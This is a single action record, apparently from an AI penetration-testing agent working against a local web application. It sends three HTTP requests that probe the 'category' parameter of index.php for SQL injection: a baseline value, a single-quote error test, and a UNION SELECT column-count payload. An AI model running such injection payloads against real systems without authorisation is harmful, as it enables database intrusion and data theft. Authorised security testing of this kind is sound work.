# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"cat_baseline","params":{"max-body-size":2048,"timeout":10,"url":"http://127.0.0.1:32986/index.php?category=Nature"},"reason":"category 参数正常值基线","tool_name":"do_http_request"},{"identifier":"cat_quote","params":{"max-body-size":4096,"timeout":10,"url":"http://127.0.0.1:32986/index.php?category=Nature%27"},"reason":"category 单引号测试 SQL 错误回显","tool_name":"do_http_request"},{"identifier":"cat_union","params":{"max-body-size":4096,"timeout":10,"url":"http://127.0.0.1:32986/index.php?category=Nature%27%20UNION%20SELECT%201,2,3--%20-"},"reason":"category UNION 测试列数","tool_name":"do_http_request"}],"identifier":"test_category_sqli"}
```

